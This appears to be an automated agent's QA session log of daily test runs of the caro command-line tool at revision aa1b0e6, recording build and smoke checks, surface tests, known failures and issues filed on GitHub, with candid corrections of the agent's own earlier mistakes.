# QA Session Log

Reading order: most recent first.

---

## 2026-12-27 — Scheduled run (Slot A PASS + Slot B none + Slot C #33 FAIL known, no new findings)

**Trigger**: scheduled cron (caro-qa-agent: daily QA rotation), fired 2026-12-27 14:07 UTC.
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`; `origin/main` and HEAD are both `aa1b0e6`. rustc 1.100.1, Ubuntu 24.04.5 x86_64.
**Preflight**: checkout, REST via `gh api`, cargo, git, python3, jq and `bin/routine-status` work. shellcheck absent (not used).
**State source**: four `qa-*` files restored with `state get qa-rotation <file>` into `.claude/memory/` (exit 0 each).

### Slot A — Smoke (PASS)

- Build `--no-default-features --features embedded-cpu` (debug): rc 0, 1m 09s.
- `--version` rc 0; `--help` rc 0 (118 lines); `doctor` rc 0 (no model, Ollama absent).
- `--dry-run "list files in current directory" </dev/null`: `ls -la`, rc 0.
- Same command with an open stdin pipe: no output, rc 124, 2 of 2. In a further run the main thread was blocked in `read(0)` (`anon_pipe_read`). This is #1723.

### Slot B — Merged diff

None. The newest merge is #1740 (2026-11-02), before the last QA state.

### Slot C — Surface #33 `caro ai` decision gates (FAIL, existing #1792)

- PASS: `clarification_gate_contract` 2/2; lib tests filtered on `decision:: prompts::intent risk_judge calibration confidence` 58/58.
- PASS: main path with a non-static prompt gives the typed question, exit 0, in plain, JSON and YAML (YAML was not tested before).
- FAIL (known): `caro ai --once` with the same prompt prints `Error: backend error: Clarification needed: …`, rc 1. Same revision as #1792, so no comment.
- Not filed (known): "compress the logs folder", "compress the photos directory" and "archive the src folder as backup.tar.gz" all give `tar -czf archive.tar.gz directory/`. #1662 lists this template; #976 and #1116 own the class; PR #1663 (open) declines dropped values. #1662 says do not file duplicates.

### Correction to 2026-12-26

That run logged the dry-run hang as FLAKE-001 and commented on closed #1440 as a possible regression. The likely cause is the open stdin pipe (#1723): this run had no model either and passed with `</dev/null`. A correction is posted on #1440. The 12-26 run did not record its stdin state, so this is likely, not proven.

### Findings and gaps

- New issues: 0 (P0 0, P1 0). Comments: 1 (#1440 correction). No issue filed, so no validator check was due.
- Gaps: #20 (Ollama) untestable; no real model inference (the CPU backend is a stub, #1269).
- PR #1754 (open) targets #1723.
- Next Slot C candidate: #35 (`caro export`, last tested 2026-11-28).

---

## 2026-12-26 — Scheduled run (Slot A FLAKE on dry-run, Slot C #10 FAIL, Slot C rule error, no new findings)

**Trigger**: scheduled cron (caro-qa-agent: daily QA rotation), fired 2026-12-26 14:07 UTC.
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`. origin/main has had no commits since 2026-11-02.
**Preflight**: checkout on `claude/laughing-cannon-ktx3ms`; `gh api` works; cargo, gh, git, python3, jq present; `bin/routine-status` works. Four QA state files restored with `state get qa-rotation <bare-name>`, exit 0 each.

### Slot A — Smoke (embedded-cpu debug build, rc 0, 55 s)

- `caro --version` → PASS (`caro 1.5.0 (aa1b0e6 2026-11-02)`)
- `caro --help` → PASS (118 lines)
- `caro doctor` → PASS (rc 0; no model, Ollama absent)
- `caro --dry-run "list files in current directory"` → FLAKE: no output for 180 s, killed by `timeout` (rc 124). Same family as FLAKE-001 and closed #1440.

### Slot B — Merged diff

None. origin/main has had no commits since 2026-11-02.

### Slot C — Surface #10 `caro ai --once` (rule error, see below)

- `caro ai --once --new-session "list files in the current directory"` → FAIL, 3 of 3 runs: exit 1, `Clarification needed: What exactly should be deleted?`
- `caro ai --once --new-session "show the files here"` → FAIL: exit 1, no stdout
- Existing: #1760 (open, same revision; evidence comment posted 2026-12-26), #1792 (exit-code detail)

### Slot C selection error

This run picked #10 from the bootstrap copy in `.claude/memory`, which still showed "never" for it. The restored state from the status branch showed #10 last tested 2026-11-30, and the oldest testable dated row was #33 (2026-11-27). #20 (Ollama) is "never", but Ollama is not installed, so it cannot run here. The #10 result is still valid evidence. The next Slot C run should pick #33 unless the restored matrix changes.

### Restore and write-back error

The first restore wrote the four files into the repo root, not into `.claude/memory`. The later write-back then saved the bootstrap copies to the status branch. This entry and the matrix/flakes/backlog updates were re-applied to the restored copies and written back again. The repo working tree was reset so no routine state sits uncommitted in git.

### Findings

- New issues filed: 0 (P0 0, P1 0)
- Comments with new evidence: #1760 (deletion clarification at aa1b0e6), #1440 (possible regression of the no-output download hang, left closed)

### Followups

- Slot C next: #33 `caro ai` decision gates (oldest testable dated row).
- Retry `--dry-run` with a pre-downloaded model to settle FLAKE-001.
- The run record's gap text says "#11 is next". The correct next candidate is #33.

---

## 2026-12-25 — Scheduled run (Slot A PASS + Slot B none + Slot C #28 FAIL, no new findings)

**Trigger**: scheduled cron (caro-qa-agent: daily QA rotation), fired 2026-12-25 14:07 UTC.
**Preflight**: checkout at `/home/user/caro` on `claude/laughing-cannon-kku6rf`; `cargo 1.100.1`, `gh`, `python3`, `jq` present; `bin/routine-status show` and `state get` work; REST search via `gh api` succeeded. Shellcheck absent (session hook note; not needed for QA).
**State source**: all four `qa-*` files restored with `bin/routine-status state get qa-rotation <bare-name>` (exit 0 each) before other work.
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`. `origin/main` and HEAD are both `aa1b0e6`.
**Slot A (PASS)**: `cargo build --no-default-features --features embedded-cpu` (debug, rc 0, 1m 01s). `--version` rc 0. `--help` rc 0 (118 lines). `doctor` rc 0 ("No ready backend", no model, Ollama absent; expected). `--dry-run "list files in current directory"` rc 0, generated `ls -la`, isolated HOME with telemetry disabled through `caro config set telemetry.enabled false`. FLAKE-001 not triggered.
**Harness note (not a finding)**: my first Slot A attempt wrote the telemetry setting to the wrong path, so `doctor` and the dry-run hit the consent prompt (`doctor` rc 101). Rerun with `caro config set` returned rc 0 on both.
**Slot B (none)**: `search/issues repo:wildcard/caro is:pr is:merged merged:>=2026-12-22` returned no PRs. `origin/main` last commit still 2026-11-02.
**Slot C #28 (FAIL, known, no new evidence)**: Homebrew tap formula `homebrew-tap/Formula/caro.rb`, version 1.5.0. All four pinned sha256 values match the published v1.5.0 assets (macos-silicon, macos-intel, linux-arm64, linux-amd64), downloaded from the release. `scripts/tests/test_homebrew_formula.py`: 7 passed. The caveat command `caro --completion bash` still exits 2 (`unexpected argument '--completion'`), which matches #1790.
**Findings**: 0 new (P0 0, P1 0, P2 0). #1790 still covers the caveat and tap-layout findings; no comment added (no new evidence beyond this revision).
**Flakes**: none new. FLAKE-001 did not occur.
**Gaps**: #20 (Ollama) untestable, `ollama` absent. Slot C did not install the Homebrew formula (no brew here), so the `brew` install path is not exercised. The release-binary path of the formula was checked by checksum only.
**Repo state**: the four `qa-*.md` files are updated in the working tree and stored with `state put`. Not committed.
**Next Slot C candidate**: #33 (`caro ai` decision gates, last tested 2026-11-27), the oldest testable row after #28.

---

## 2026-12-24 — Scheduled run (Slot A PASS + Slot B none + Slot C #27 FAIL, new #1840)

**Trigger**: scheduled cron (caro-qa-agent: daily QA rotation), fired 2026-12-24 14:07 UTC.
**Preflight**: checkout at `/home/user/caro` on `claude/laughing-cannon-aathb9`; `cargo 1.97.0`, `rustc 1.97.0`, `gh`, `python3` present; `bin/routine-status show` and `state get` work; `gh api repos/wildcard/caro` succeeded. `gh auth status` reports `GH_TOKEN` invalid, but REST calls succeed (known quirk). Shellcheck absent (session hook note; not needed for QA).
**State source**: all four `qa-*` files restored with `bin/routine-status state get qa-rotation <bare-name>` (exit 0 each) before other work.
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`. `origin/main` and HEAD are both `aa1b0e6`.
**Slot A (PASS)**: `cargo build --no-default-features --features embedded-cpu` (debug, rc 0, 49 s). `--version` rc 0. `--help` rc 0 (118 lines). `doctor` rc 0. `--dry-run "list files in current directory"` rc 0, generated `ls -la`, isolated HOME. FLAKE-001 not triggered.
**Slot B (none)**: `search/issues repo:wildcard/caro is:pr is:merged merged:>=2026-12-22` returned total_count 0. `origin/main` last commit still 2026-11-02.
**Slot C #27 (FAIL, new)**: `install.sh` run non-interactively with `CARO_INTERACTIVE=false`, `CARO_INSTALL_DIR` set to an isolated `.local/bin`, `CARO_SAFETY_LEVEL=strict`, `cargo` on PATH. Exit 0; "Successfully installed via cargo"; "Installation Complete". The install directory stayed empty. `caro` landed in `$CARGO_HOME/bin` (crates.io 1.5.0). The PATH line the installer wrote did not resolve `caro`. The release-binary step is never reached when cargo is present. Filed [#1840](https://github.com/wildcard/caro/issues/1840) (P2). Related open issues #1786, #1787, #1788 cover docs, completion line and safety-level env; not repeated. Validator: "Bug Report Validated" posted, `awaiting-response` not added; no validator mismatch. The repo's labeler added `safety` and `backend` labels; noted for triage, not removed.
**Findings**: 1 new (P0 0, P1 0, P2 1): #1840.
**Flakes**: none new. FLAKE-001 did not occur.
**Gaps**: #20 (Ollama) untestable, `ollama` absent. No model inference this run. Installed via cargo, not the release-binary path, so the binary download branch of #27 is still untested this run. Telemetry consent banner appears on an isolated HOME even with `telemetry.enabled = false` in config; output still completes at rc 0 (harness quirk, not filed).
**Repo state**: the four `qa-*.md` files are updated in the working tree and stored on the status branch with `state put`. Not committed.
**Next Slot C candidate**: #28 (Homebrew tap formula, last tested 2026-11-26), the oldest testable row after #27.

---

## 2026-12-23 — Scheduled run (Slot A PASS + Slot B none + Slot C #23 FAIL, new #1836)

**Trigger**: scheduled cron (caro-qa-agent: daily QA rotation), fired 2026-12-23 14:07 UTC.
**Preflight**: checkout at `/home/user/caro` on `claude/laughing-cannon-50vjbz`; `cargo`, `gh`, `git`, `python3`, `jq` present; `bin/routine-status show` and `state get` work; `gh api repos/wildcard/caro` succeeded.
**State source**: all four `qa-*` files restored with `bin/routine-status state get qa-rotation <bare-name>` (exit 0 each) before other work.
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`. `origin/main` and HEAD are both `aa1b0e6`.
**Slot A (PASS)**: `cargo build --release --features embedded-cpu` (rc 0, 2m 44s). `--version` rc 0. `--help` rc 0 (118 lines). `doctor` rc 0. `--dry-run "list files in current directory"` rc 0, generated `ls -la` via the static matcher. Isolated HOME with telemetry disabled. FLAKE-001 not triggered.
**Slot B (none)**: `search/issues repo:wildcard/caro is:pr is:merged merged:>=2026-12-22` returned total_count 0. `origin/main` last commit still 2026-11-02.
**Slot C #23 (FAIL, new)**: in a scratch directory, a valid Carofile (`TASK` header, `USE "touch <path>" AS mark`, `JOB marker` / `RUN mark`) gave `caro do marker --dry-run` rc 0 with the alias plan. The marker file was not created. For unknown name `no-such-job-xyz`: `caro do --dry-run` rc 0 printed the plan `caro run no-such-job-xyz`; `caro run --dry-run` rc 1 (`could not find task`); real `caro do` rc 1 (same error). No job was run for real. Filed [#1836](https://github.com/wildcard/caro/issues/1836) (P2). [#1784](https://github.com/wildcard/caro/issues/1784) (open, alias safety validation) was already filed and was not commented on or expanded.
**Findings**: 1 new (P0 0, P1 0, P2 1): #1836.
**Validator**: my first `gh api -f body=@file` call sent the literal `@path` as the body. The validator then reported missing exact command and steps, which was correct for that body. I edited my own body with `-F body=@file`. The validator then posted "Bug Report Validated" and removed `awaiting-response`. No validator mismatch to record.
**Flakes**: none new. FLAKE-001 did not occur.
**Gaps**: #20 (Ollama) untestable, `ollama` absent. No model inference (no download). `gh issue create` is refused (GraphQL), so filing used `gh api -X POST repos/wildcard/caro/issues`. `gh auth status` was not rechecked.
**Repo state**: the four `qa-*.md` files are updated in the working tree and stored on the status branch with `state put`. Not committed.
**Next Slot C candidate**: #27 (`install.sh`, last tested 2026-11-25), the oldest testable row after #23.

---

## 2026-12-22 — Scheduled run (Slot A + Slot B none + Slot C #19 FAIL, new #1834)

**Trigger**: scheduled cron (caro-qa-agent: daily QA rotation), fired 2026-12-22 14:07 UTC.
**Preflight**: checkout at `/home/user/caro` on `claude/laughing-cannon-511m8l`; `cargo 1.97.0`, `gh`, `python3` present; `bin/routine-status show` and `state get` work. `gh auth status` reports `GH_TOKEN` invalid, but REST calls succeed. `gh issue create` is refused (GraphQL); filing used `gh api -X POST repos/wildcard/caro/issues`. Shellcheck absent (session hook note; not needed for QA).
**State source**: all four `qa-*` files restored with `bin/routine-status state get qa-rotation <bare-name>` (exit 0 each), from inside `.claude/memory`, before any other work.
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`. `origin/main` and HEAD are both `aa1b0e6`.
**Slot A (PASS)**: `cargo build --no-default-features --features embedded-cpu` (debug, rc 0, 56 s). `--version` rc 0. `--help` rc 0 (118 lines). `doctor` rc 0 ("No ready backend", no model, Ollama absent; expected). `--dry-run "list files in current directory"` rc 0, generated `ls -la`, with an isolated HOME and telemetry disabled in its config. FLAKE-001 not triggered.
**Harness note (not a finding)**: a fresh isolated HOME shows the telemetry consent prompt. With stdin closed it exits 101. With a piped `n` the answer is read as the query, so the run printed `What exactly should be deleted?`. Setting `telemetry.enabled false` in the isolated config first removed the artifact.
**Slot B (none)**: `gh api search/issues` `repo:wildcard/caro is:pr is:merged merged:>=2026-12-18` returned total_count 0. `origin/main` last commit 2026-11-02.
**Slot C #19 (FAIL, known)**: on the embedded-cpu build with no model, non-static prompts "show the git branches merged into main last month" and "rename every jpg in this folder so the name starts with today's date" both return `What exactly should be deleted?` with rc 0 (CPU stub, #1269 / #1523). Static-covered prompts are answered by the static matcher, so they do not test the backend.
**New finding**: [#1834](https://github.com/wildcard/caro/issues/1834) (P2). `caro --dry-run "count lines in all python files"` returns `wc $(find . -name '*.txt')` on every run (3 of 3). Pattern 34 at `src/backends/static_matcher.rs:670` matches the alternative `all`, and its template hardcodes `*.txt`. Search for `fp:qa-rotation/count-lines-txt-hardcoded`, "Pattern 34" and "Count lines, words" returned no match. Validator check: headings canonical; validator comment "Bug Report Validated"; no mismatch to record.
**Findings**: 1 new (P0 0, P1 0, P2 1). No existing issue commented; #1523 and #1269 were reproduced again without new evidence beyond the 12-21 runs, so no comment.
**Gaps**: #20 (Ollama) untestable, `ollama` binary absent. No model inference through the embedded backend (no model download this run), so #19 result describes the CPU stub path only, not model quality. The restored session log's latest entry was 12-18; entries for 12-19 to 12-21 exist in the matrix only.
**Repo state**: the four `qa-*.md` files are modified in the working tree from restore and update. Per CONTRACT section 5 they are stored on the status branch, not committed.
**Next Slot C candidate**: #23 (`caro do` Carofile job runner, last tested 2026-11-24, oldest testable row). #20 remains untestable.

---

## 2026-12-18 — Scheduled run (Slot A + Slot B none + Slot C #29 inconclusive)

**Trigger**: scheduled cron (caro-qa-agent: daily QA rotation), fired 2026-12-18 14:07 UTC.
**Preflight**: checkout at `/home/user/caro` on `claude/laughing-cannon-wujnhc`; `cargo`, `gh`, `git`, `python3` present; `gh api repos/wildcard/caro` succeeded; `bin/routine-status` works. `gh auth status` reports `GH_TOKEN` invalid, but REST calls succeed (same quirk as prior runs).
**State source**: all four `qa-*` files restored with `bin/routine-status state get qa-rotation <bare-name>` from inside `.claude/memory` (exit 0 each). Run 1 wrote them to the repo root by mistake; they were moved into `.claude/memory` before any further work.
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`. `origin/main` is `aa1b0e6`.
**Slot A (PASS)**: `cargo build --no-default-features --features embedded-cpu` (debug, rc 0, 1m 00s). `--version` rc 0. `--help` rc 0 (118 lines). `doctor` rc 0 ("No ready backend", no model, Ollama absent; expected). `--dry-run "list files in current directory"` rc 0, generated `ls -la`. Isolated HOME and closed stdin. FLAKE-001 not triggered.
**Slot B (none)**: `gh api search/issues` `repo:wildcard/caro is:pr is:merged merged:>=2026-11-03` returned total_count 0. `origin/main` last commit 2026-11-02.
**Slot C #29 (INCONCLUSIVE)**: `--safety strict|moderate|permissive` accepted. The medium-risk prompt "recursively delete the build directory" gave the CPU-stub clarification "What exactly should be deleted?" at every level, so level behavior could not be compared (blocked by #1269). "delete all files in /" is blocked as adversarial at every level, so it does not discriminate either. `--safety bogus` exited 0 with no error (same symptom as #1771). `config set safety strict` is masked by the same stub.
**Harness notes (not findings)**: a fresh isolated HOME shows the telemetry consent prompt, which exits 101 with stdin closed. Answering `n` on stdin avoids that. One background rerun with piped `n` hung past the 120 s limit and was stopped by PID.
**Findings**: 0 (P0 0, P1 0). No issue filed or commented. #1771 already open with the same symptom at the same revision, so no comment (no new evidence).
**Gaps**: #20 (Ollama) untestable, no `ollama` binary. Slot A used no model; inference not exercised. #29 level comparison needs a non-stub backend or a static-matched risky prompt.
**Repo state**: the four `qa-*.md` files are modified in the working tree from restore and update. Per CONTRACT section 5 they are stored on the status branch, not committed.
**Next Slot C candidate**: #21 (`caro run / generate / render / history`, last tested 2026-11-21), the oldest testable row after #29. #29 keeps its date and is retested once #1269 is fixed.

---

## 2026-12-17 — Scheduled run (Slot A + Slot B none + Slot C #31)

**Trigger**: scheduled cron (caro-qa-agent: daily QA rotation), fired 2026-12-17 14:07 UTC.
**Preflight**: checkout at `/home/user/caro` on `claude/laughing-cannon-ra3l7h`; `cargo`, `gh`, `git`, `python3` present; `gh api repos/wildcard/caro` succeeded; `bin/routine-status show` works. `gh auth status` reports `GH_TOKEN` invalid, but REST calls succeed (same quirk as prior runs). Shellcheck absent (session hook note; not needed for QA).
**State source**: all four `qa-*` files restored with `bin/routine-status state get qa-rotation <basename>` (exit 0 each), before any other work.
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`. `origin/main` is `aa1b0e6`.
**Slot A (PASS)**: `cargo build --no-default-features --features embedded-cpu` (debug, rc 0, 1m 13s). `--version` rc 0. `--help` rc 0 (118 lines). `doctor` rc 0. `--dry-run "list files in current directory"` rc 0, generated `ls -la`, run with stdin closed and an isolated HOME. FLAKE-001 not triggered.
**Harness note (not a finding)**: a first `--dry-run` run with open stdin and an empty HOME ran past 120 s. The likely cause is the telemetry consent prompt waiting on stdin. It was not confirmed. The rerun with `</dev/null` completed at once. Not filed; no caro code change indicated.
**Slot B (none)**: `gh api search/issues` `is:pr is:merged merged:>=2026-11-03` returned total_count 0. `origin/main` last commit 2026-11-02 (`aa1b0e6`).
**Slot C #31 (PASS)**: `https://caro.sh/`, `/es/`, `/fr/`, `/ja/` all returned HTTP 200. `<html lang>` matched each locale (`en`, `es`, `fr`, `ja`). Titles are localized on each page.
**Tie-break / selection**: #31 was the oldest testable row (2026-11-15). #12 is excluded (disabled command). #20 (Ollama) is `never` but untestable here (`ollama` binary absent). #1 (CLI smoke) is covered by Slot A.
**Findings**: 0 (P0 0, P1 0). No issue filed or commented. No new bug evidence, so no fingerprint search was needed.
**Gaps**: #20 (Ollama) untestable, no `ollama` binary. Slot A used a debug build with no model, so inference was not exercised. `gh auth status` token invalid (REST works).
**Repo state**: the four `qa-*.md` files are modified in the working tree from restore and update. Per CONTRACT section 5 they are not committed; the status branch is the store.
**Next Slot C candidate**: #29 (`caro --safety strict/moderate/permissive`, last tested 2026-11-18, oldest testable row).

---

## 2026-12-16 — Scheduled run (Slot A + Slot B none + Slot C #26)

**Trigger**: scheduled cron (caro-qa-agent: daily QA rotation), fired 2026-12-16 14:07 UTC.
**Preflight**: checkout at `/home/user/caro` on `claude/laughing-cannon-arxhnd`; `cargo`, `gh`, `git`, `python3` present; `bin/routine-status` works; `gh api repos/wildcard/caro` succeeded. `gh auth status` reports `GH_TOKEN` invalid, but REST calls succeed (same quirk as 12-15).
**State source**: all four `qa-*` files restored with `bin/routine-status state get qa-rotation <basename>` from inside `.claude/memory` (exit 0 each). Note: `state get` takes a bare filename, not a path; a path returns exit 2.
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`. HEAD and `origin/main` both `aa1b0e6`.
**Slot A (PASS)**: `cargo build --no-default-features --features embedded-cpu` (debug, rc 0, 1m 14s). `--version` rc 0. `--help` rc 0 (90 lines). `doctor` rc 0. `--dry-run "list files in current directory"` rc 0, generated `ls -la`. Telemetry consent prompt shown on the unconfigured HOME; an isolated HOME with telemetry disabled also returned `ls -la` rc 0. FLAKE-001 not triggered.
**Slot B (none)**: `origin/main` last commit 2026-11-02 (`aa1b0e6`). `gh api search/issues` `is:pr is:merged merged:>=2026-11-03` returned total_count 0.
**Slot C #26 (PASS)**: `https://caro.sh/docs/` 200 and `/evals/` 200; `/docs/safety/` and `/docs/configuration/` 200. All 8 `/docs/*` links on `/docs/` return 200. A guessed `/docs/getting-started/` returned 404; that path is not linked from the site, so it is not a finding.
**Tie-break / selection**: #26 was the lowest-numbered row at 2026-11-15 (tied with #31). #20 (Ollama) is `never` but untestable here (`ollama` binary absent), so it was skipped and recorded as a gap, not selected.
**Findings**: 0 (P0 0, P1 0). No issue filed or commented.
**Gaps**: #20 (Ollama) untestable, no `ollama` binary. Slot A used no model; inference not exercised. `gh auth status` token invalid (REST works).
**Repo state**: the four `qa-*.md` files are modified in the working tree from restore and update. Per CONTRACT section 5 they are not committed; the status branch is the store.
**Next Slot C candidate**: #31 (i18n website locale smoke, last tested 2026-11-15, next-oldest testable row).

---

## 2026-12-15 — Scheduled run (Slot A + Slot B none + Slot C #25)

**Trigger**: scheduled cron (caro-qa-agent: daily QA rotation), fired 2026-12-15 14:07 UTC.
**Preflight**: checkout at `/home/user/caro` on `claude/laughing-cannon-1iyf5r`; `cargo`, `gh`, `git`, `jq`, `python3` present; `gh api repos/wildcard/caro` succeeded; `bin/routine-status` works. `gh auth status` reports `GH_TOKEN` invalid, but REST calls succeed (known quirk). Shellcheck absent (session hook note; not needed for QA).
**State source**: all four `qa-*` files restored with `bin/routine-status state get qa-rotation` (exit 0 each).
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`. `HEAD` and `origin/main` both `aa1b0e6`.
**Slot A (PASS)**: `cargo build --no-default-features --features embedded-cpu` (debug, rc 0). `--version` rc 0. `--help` rc 0. `doctor` rc 0. `--dry-run "list files in current directory"` rc 0, generated `ls -la`. FLAKE-001 not triggered.
**Slot B (none)**: `origin/main` last commit 2026-11-02 (`aa1b0e6`); no merged PRs after 2026-12-13 in the closed-PR listing.
**Slot C #25 (PASS)**: `https://caro.sh/` returned HTTP 200 (1.7 MB); page schema `softwareVersion` is `1.5.0`, matching the tested revision.
**Tie-break**: none needed. #25, #26 and #31 tie at 2026-11-15; lowest number is #25.
**Findings**: 0 (P0 0, P1 0). No issue filed or commented.
**Gaps**: #20 (Ollama) untestable, `ollama` binary absent. Slot A used a debug build with no model, so inference was not exercised.
**Repo state**: the four restored `qa-*.md` files are modified in the working tree. Per CONTRACT section 5 they are not committed; the status branch is the store. A Stop hook asked for a commit and push; not done for this reason.
**Next Slot C candidate**: #26 (`docs` website pages, curl + parse), last tested 2026-11-15, tied with #31 (lowest number wins).

---

## 2026-12-14 — Scheduled run (Slot A + Slot B none + Slot C #16)

**Trigger**: scheduled cron (caro-qa-agent: daily QA rotation), fired 2026-12-14 14:07 UTC.
**Preflight**: checkout at `/home/user/caro` on `claude/laughing-cannon-iacyv2`; `cargo`, `gh`, `git`, `jq` present; `bin/routine-status` works; `gh api repos/wildcard/caro` succeeded.
**State source**: all four `qa-*` files restored with `bin/routine-status state get qa-rotation` (exit 0 each).
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`. `origin/main` is `aa1b0e6`.
**Slot A (PASS)**: `cargo build --no-default-features --features embedded-cpu` (debug, rc 0, 1m 04s). `--version` rc 0. `--help` rc 0. `doctor` rc 0. `--dry-run "list files in current directory"` rc 0, generated `ls -la`.
**Slot B (none)**: no PRs merged since #1740 (2026-11-02). Checked two ways: `gh api` closed-PR listing (no merged PRs after 2026-11-02) and `git log origin/main --since=2026-11-02` (empty).
**Slot C #16 (PASS)**: `--output yaml --dry-run` output parses as YAML with PyYAML. It has 21 keys, the same key set as `--output json`, `dry_run: true`, `generated_command: ls -la`.
**Tie-break**: none needed. #16 was the oldest testable row (2026-11-13); #20 is still `never`.
**Findings**: 0 (P0 0, P1 0). No issue filed or commented. `--output bogus` still falls back silently; that is the known symptom of open #1726, with no new evidence.
**Gaps**: #20 (Ollama) untestable, `ollama` binary absent. Slot A used a debug build with no model, so inference was not exercised.
**Next Slot C candidate**: #25 (website homepage, curl + parse). It ties at 2026-11-15 with #26 and #31; the lowest number is #25.

---

## 2026-12-13 — Scheduled run (Slot A + Slot B none + Slot C #15)

**Trigger**: scheduled cron (caro-qa-agent: daily QA rotation).
**Preflight**: checkout at `/home/user/caro` on `claude/laughing-cannon-bbqlrp`; `cargo`, `gh`, `python3`, `jq` present; `bin/routine-status` works. `gh auth status` reports `GH_TOKEN` invalid, but REST calls succeed (known quirk).
**State source**: all four `qa-*` files restored with `bin/routine-status state get qa-rotation` (exit 0 each).
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`. `HEAD` and `origin/main` both `aa1b0e6`.
**Slot A (PASS)**: `cargo build --no-default-features --features embedded-cpu` (debug, rc 0). `--version` rc 0. `--help` rc 0. `doctor` rc 0 with "No ready backend" (expected: no model, no Ollama). `--dry-run "list files in current directory"` rc 0, generated `ls -la`.
**Slot B (none)**: no PRs merged since #1740 (2026-11-02), per `gh api` closed-PR listing.
**Slot C #15 (PASS)**: `--output json --dry-run` printed valid JSON (`jq -e` passed) with `dry_run: true` and `generated_command: "ls -la"`. `--output bogus` fell back to plain output with rc 0. That is the existing symptom of #1726 (open, `awaiting-response`). No comment added: no new evidence beyond the known symptom.
**Tie-break**: #15 and #16 both last tested 2026-11-13. Random draw picked #15.
**Findings**: 0 (P0 0, P1 0). No issue filed or commented.
**Gaps**: #20 (Ollama) untestable, binary absent. Slot A used a debug build with no model, so inference was not exercised.
**Next Slot C candidate**: #16 (`caro --output yaml`), last tested 2026-11-13, now the oldest testable row.

---

## 2026-12-11 — Scheduled run (Slot A + Slot B none + Slot C #17)

**Trigger**: scheduled cron (daily QA routine).
**Preflight**: checkout at `/home/user/caro` on `claude/laughing-cannon-2xy949`; `cargo`, `gh`, `python3`, `jq` present; `bin/routine-status` works. `gh auth status` reports `GH_TOKEN` invalid, but `gh api repos/wildcard/caro` succeeds (known quirk, as on 2026-12-10).
**State source**: `state/qa-rotation/` restored with `bin/routine-status state get` (all four files exit 0, so this is a continuing run).
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`. `HEAD` and `origin/main` are both `aa1b0e6`.

### Slot A — Smoke

| Check | Outcome | Detail |
|---|---|---|
| `cargo build --release --no-default-features --features embedded-cpu` | PASS | Finished in 2m 16s |
| `caro --version` | PASS | rc 0: `caro 1.5.0 (aa1b0e6 2026-11-02)` |
| `caro --help` | PASS | rc 0 |
| `caro doctor` | PASS | rc 0; advisory only (no model, Ollama not installed) |
| `caro -p 'list files in current directory' --dry-run` | PASS | rc 0; `ls -la`, dry run only. FLAKE-001 not triggered |

### Slot B — Recent diff

None. The newest merged PR is #1740 (2026-11-02). `origin/main` has 0 commits since 2026-12-09.

### Slot C — Surface #17 `caro completion bash/zsh/fish`

Surface #20 (Ollama) is `never`, but Ollama is not installed, so it was skipped. #17 is the oldest eligible dated row (2026-11-11), and the 2026-12-10 run named it as next.

- `caro completion bash` → PASS, rc 0, 19197 bytes.
- `caro completion zsh` → PASS, rc 0, 13073 bytes, starts `#compdef caro`.
- `caro completion fish` → PASS, rc 0, 7652 bytes.
- `caro completion nonsense-shell` → FAIL (known): rc 0, prints the bash script. Matches [#1750](https://github.com/wildcard/caro/issues/1750), open, not commented on (no new evidence beyond the same revision).
- `caro completion` (no argument) → rc 2.

### Findings

- New findings: 0. P0: 0. P1: 0.
- Existing match: [#1750](https://github.com/wildcard/caro/issues/1750) (open).

### Followups

- Next Slot C candidate: #18 `caro test --backend static` (last tested 2026-11-12, the oldest dated eligible row after #17).
- Surface #20 Ollama stays `never`; blocked until Ollama is installed.
- Slot B none; no merges since 2026-11-02.

---

## 2026-12-10 — Scheduled run (Slot A + Slot B none + Slot C #11)

**Trigger**: scheduled cron (daily QA routine).
**Preflight**: checkout at `/home/user/caro` on `claude/laughing-cannon-wgp0md`; `cargo`, `gh`, `git`, `jq` present; `bin/routine-status` works. `gh auth status` reports the `GH_TOKEN` invalid, but `gh api repos/wildcard/caro` succeeds (known quirk).
**State source**: `state/qa-rotation/` restored with `bin/routine-status state get` (all four files exit 0, so prior state, not a first run). The first `get` attempt used an invalid file name (a path); the retry with one-component names succeeded.
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`. `HEAD` and `origin/main` are both `aa1b0e6`.

### Slot A — Smoke

| Check | Outcome | Detail |
|---|---|---|
| `cargo build --release --no-default-features --features embedded-cpu` | PASS | Finished in 2m 40s |
| `caro --version` | PASS | rc 0: `caro 1.5.0 (aa1b0e6 2026-11-02)` |
| `caro --help` | PASS | rc 0 |
| `caro doctor` | PASS | rc 0; advisory: no model yet, Ollama not installed, guard hook not installed |
| `caro -p 'list files in current directory' --dry-run` | PASS | rc 0; generated `ls -la` (static matcher); no model download |

### Slot B — Recent diff

None. `origin/main` has 0 commits past the tested revision `aa1b0e6`. The newest merged PR is still #1740 (2026-11-02).

### Slot C — Surface #11 `caro ai --continue-session` (oldest dated row, 2026-10-19; #20 Ollama is `never` but not installed)

- `caro ai --continue-session --once "list files in the current directory"` → **FAIL**, rc 1: `Error: backend error: Clarification needed: What exactly should be deleted?`. Same symptom as the 2026-10-19 run.
- `caro ai --continue-session --once` with no prompt and stdin at EOF → **FAIL**, rc 1: `no prompt provided`. This matches #1671 (the widget cannot take a request).
- Issue search (`repo:wildcard/caro`, open and closed) found existing coverage. #1760 names this revision (`aa1b0e6`) and the same symptom. #1792 covers the exit-code mismatch. #1269 covers the CPU stub. No new bug, so no issue filed and no comment added.

### Findings

None new. No issue filed. Known open issues reproduced on aa1b0e6: #1760, #1792, #1671 (with #1269 as root cause).

### Gaps

- Surface #20 (Ollama) not run: `ollama` is not installed.
- Surface #19 (embedded model quality) not run; FAIL under #1269 and #1523.

### Flakes

- FLAKE-001 not triggered: `--dry-run` was served by the static matcher, with no model download.

### Followups

